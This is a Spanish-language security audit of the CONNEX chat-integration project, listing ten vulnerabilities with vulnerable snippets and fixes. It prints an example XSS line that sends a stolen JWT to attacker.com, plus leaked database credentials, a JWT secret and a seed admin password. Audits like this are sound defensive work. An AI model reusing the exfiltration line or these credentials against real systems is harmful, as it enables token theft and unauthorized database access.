# AUDITORÍA DE SEGURIDAD — CONNEX

> Fecha de auditoría: 2026-05-31
> Última revisión: 2026-05-31
> Estado del proyecto: Fase 1 — Estabilización

---

## RESUMEN GENERAL

Se identificaron **10 vulnerabilidades** reales en el código fuente. De ellas, **4 fueron resueltas** en la sesión del 2026-05-31. Quedan **6 abiertas**.

---

## CLASIFICACIÓN POR SEVERIDAD

| Severidad | Total | Resueltas | Abiertas |
|-----------|-------|-----------|---------|
| CRÍTICA   | 3     | 3         | 0       |
| ALTA      | 4     | 3         | 1       |
| MEDIA     | 3     | 0         | 3       |

---

## VULNERABILIDADES CRÍTICAS

### ~~SEC-01~~ — `backend/.env` — ✅ PARCIALMENTE RESUELTO

**Credenciales reales versionadas en Git**

El archivo `.env` estuvo commiteado con credenciales en texto plano:

```
JWT_SECRET=supersecret_dev_key
MSSQL_SERVER=JoseMsD21
MSSQL_USER=connex_user
MSSQL_PASSWORD=ConnexDev2024!
```

**Estado:** `.env` ya estaba en `.gitignore` (confirmado con `git check-ignore`). Las credenciales comprometidas siguen en el historial de Git.

**Pendiente (acción manual):**
- Rotar `JWT_SECRET` y `MSSQL_PASSWORD` en el `.env` local con valores nuevos generados
- Ejecutar `BFG Repo-Cleaner` si el repositorio se hace público
- Cambiar el password del usuario `connex_user` en SQL Server

**Cómo generar un JWT_SECRET seguro:**
```bash
node -e "console.log(require('crypto').randomBytes(48).toString('base64'))"
```

---

### ~~SEC-02~~ — `backend/src/db/initDb.js:11` — ✅ RESUELTO commit `333fe5d`

**SQL Injection en creación de base de datos**

El nombre de la base de datos se concatenaba directamente en la query SQL:

```javascript
// VULNERABLE (eliminado)
const checkDb = `SELECT * FROM sys.databases WHERE name = '${dbName}'`;
const result = await masterPool.request().query(checkDb);
```

**Fix aplicado:** Query parametrizada + validación del formato del nombre:

```javascript
// Reject names with special characters to prevent SQL injection via bracket escaping
const DB_NAME_PATTERN = /^[a-zA-Z0-9_]+$/;
if (!DB_NAME_PATTERN.test(dbName)) {
  throw new Error(`Invalid MSSQL_DATABASE value: "${dbName}". Only alphanumeric and underscores allowed.`);
}

const result = await masterPool.request()
  .input('dbName', mssql.NVarChar(128), dbName)
  .query('SELECT name FROM sys.databases WHERE name = @dbName');
```

---

### ~~SEC-03~~ — `backend/src/middleware/auth.js` + `backend/src/controllers/authController.js` — ✅ RESUELTO commit `a0c12bd`

**FALLBACK_SECRET hardcodeado y público**

Si `JWT_SECRET` no estaba definido, el sistema usaba un secreto conocido que permitía forjar tokens con cualquier rol:

```javascript
// VULNERABLE (eliminado)
const FALLBACK_SECRET = 'dev_key_only_for_development';
const secret = JWT_SECRET || FALLBACK_SECRET;
```

**Fix aplicado:** El servidor lanza error en startup si `JWT_SECRET` no está definido, en todos los entornos:

```javascript
if (!JWT_SECRET) {
  throw new Error(
    'JWT_SECRET environment variable is not defined. ' +
    'Add it to your backend/.env file (see .env.example).'
  );
}
```

---

## VULNERABILIDADES ALTAS

### ~~SEC-04~~ — `backend/src/db/seed.js` — ✅ RESUELTO commit `323ea60`

**Contraseñas de usuarios hardcodeadas en código fuente**

Los 7 usuarios de seed tenían `passwordFallback` con contraseñas memorizables en texto plano:

```javascript
// VULNERABLE (eliminado)
{ passwordFallback: 'AdminConnex2025++', email: 'admin@connex.io' },
```

**Fix aplicado:** Se eliminaron todos los `passwordFallback`. En desarrollo, la contraseña se deriva del nombre de la variable de entorno (no memorable). En producción, lanza error si la variable no está definida:

```javascript
const resolvePassword = (seedUser) => {
  const envPassword = process.env[seedUser.passwordEnvKey];
  if (envPassword) return envPassword;

  if (IS_PRODUCTION) {
    throw new Error(`Missing required env var: ${seedUser.passwordEnvKey}.`);
  }

  // Dev fallback — derived from env key name, not a hardcoded memorable string
  return `${seedUser.passwordEnvKey}_${DEV_PASSWORD_SUFFIX}`;
};
```

---

### SEC-05 — `backend/src/controllers/whatsappController.js:46`
**Riesgo de exposición del accessToken de WhatsApp**

Aunque el servicio intenta omitir `accessToken` en la respuesta:
```javascript
const { accessToken, ...safeConfig } = row;
return safeConfig;
```

Si hay un error en el flujo o si se usa `getFullConfig()` sin filtrar, el token se expone. Un atacante autenticado obtendría acceso a la API de Meta con ese token.

**Impacto real:** Con el `accessToken` de WhatsApp Business se pueden enviar mensajes, leer conversaciones y modificar webhooks en nombre del negocio.

**Solución:** Garantizar el filtrado en el controller, no solo en el service:
```javascript
exports.getConfig = async (request, reply) => {
  const config = await whatsappService.fetchChannelConfig();
  const { accessToken: _omit, ...safe } = config;
  sendSuccess(reply, { config: safe }, 200);
};
```

---

### ~~SEC-06~~ — `backend/src/routes/whatsappRoutes.js` — ✅ RESUELTO
**Webhook de WhatsApp sin verificación de firma HMAC**

El endpoint POST `/api/whatsapp/webhook` respondía `200` sin verificar la firma criptográfica de Meta.

**Fix aplicado:**
- `whatsappRoutes.js`: `addContentTypeParser` con `parseAs: 'buffer'` captura el raw body antes de que Fastify parsee JSON, lo expone como `request.rawBody`
- `whatsappController.js`: `isValidWhatsAppSignature()` verifica `X-Hub-Signature-256` con `crypto.timingSafeEqual` antes de responder
- `whatsappService.js`: campo `appSecret` agregado a config en memoria y en DB
- `initDb.js`: migración `migrateWhatsAppAppSecret` agrega columna `appSecret NVARCHAR(200)` a `whatsapp_channels`
- Ahora devuelve `403` si la firma es inválida o falta `appSecret` configurado

**Nota operacional:** El `appSecret` se configura via `PUT /api/whatsapp/config` con el campo `appSecret` (valor del Facebook App Secret del panel de Meta).

---

### ~~SEC-07~~ — `backend/src/controllers/telegramController.js` — ✅ RESUELTO
**Webhook de Telegram con validación condicional — saltaba si no estaba configurado**

**Fix aplicado:** Validación ahora obligatoria y anterior al `reply.status(200)`:
```javascript
if (!config.secretToken || incomingSecret !== config.secretToken) {
  return reply.status(403).send({ error: 'Forbidden' });
}
reply.status(200).send({ status: 'ok' });
```
Si `secretToken` no está configurado en CONNEX, el webhook rechaza todo con `403`.

---

## VULNERABILIDADES MEDIAS

### SEC-08 — `frontend/src/services/api.js:22`
**JWT almacenado en `localStorage` — vulnerable a XSS**

```javascript
const token = localStorage.getItem('connex_token');
```

`localStorage` es accesible desde cualquier script JavaScript de la página. Si hay un XSS (contenido de mensajes sin sanitizar, dependencia comprometida, etc.), el token puede ser robado.

**Cómo se explota:**
```javascript
// Script inyectado via XSS en un mensaje de chat
fetch('https://attacker.com/?t=' + localStorage.getItem('connex_token'));
```

**Solución recomendada:** Migrar a cookies `HttpOnly` en una iteración futura:
```
Set-Cookie: connex_token=...; HttpOnly; Secure; SameSite=Strict
```
**Solución temporal:** Usar `sessionStorage` — se elimina al cerrar la pestaña.

---

### SEC-09 — `frontend/src/components/Login.jsx:55`
**Token no se valida por expiración al leerlo**

```javascript
const token = localStorage.getItem('connex_token');
if (!token) { setError(...); return; }
setIsAuthenticated(true); // no verifica si el token expiró
```

**Impacto:** UX confusa — el usuario parece autenticado localmente pero recibe `401` en la primera llamada a la API.

**Solución:**
```javascript
const isTokenValid = (token) => {
  try {
    const payload = JSON.parse(atob(token.split('.')[1]));
    return payload.exp * 1000 > Date.now();
  } catch {
    return false;
  }
};
if (!token || !isTokenValid(token)) {
  localStorage.removeItem('connex_token');
  setError('Sesión expirada. Por favor, vuelve a ingresar.');
  return;
}
```

---

### SEC-10 — `backend/src/middleware/errorHandler.js:6`
**Stack traces completos en logs de producción**

```javascript
console.error(`[${new Date().toISOString()}] Error:`, {
  statusCode, message, path: request.url
});
```

En producción, si los logs se almacenan o son accesibles, revelan rutas internas, versiones de librerías y estructura del código.

**Solución:**
```javascript
const errorId = uuidv4();
console.error(`[${errorId}]`, { statusCode, stack: error.stack, path: request.url });
reply.status(statusCode).send({
  success: false,
  error: statusCode >= 500 ? 'Error interno del servidor' : message,
  errorId
});
```

---

## ORDEN DE ATENCIÓN

```
✅ RESUELTO (2026-05-31):
   SEC-03 — FALLBACK_SECRET eliminado de auth.js y authController.js    commit a0c12bd
   SEC-02 — Query parametrizada en initDb.js + validación de nombre DB  commit 333fe5d
   SEC-04 — passwordFallback eliminados de seed.js                      commit 323ea60
   SEC-01 — .env en .gitignore (ya estaba). Credenciales en historial
             → PENDIENTE MANUAL: rotar JWT_SECRET y MSSQL_PASSWORD en .env local

🟠 ESTA SEMANA (previenen ataques en staging/producción):
   ✅ SEC-06 — HMAC verification en webhook de WhatsApp (rawBody + timingSafeEqual)
   ✅ SEC-07 — secretToken obligatorio en webhook de Telegram (403 si falta)
   3. SEC-05 — Garantizar filtrado de accessToken en whatsappController (no solo en service)

🟡 PRÓXIMAS 2 SEMANAS (hardening):
   4. SEC-10 — Implementar errorId en respuestas de error + ocultar stack en producción
   5. SEC-09 — Validar expiración del JWT al leerlo en Login.jsx

🟢 CUANDO SE IMPLEMENTE AUTENTICACIÓN AVANZADA:
   6. SEC-08 — Migrar token de localStorage a cookies HttpOnly
               Implementar refresh token con access token de 15 minutos
```
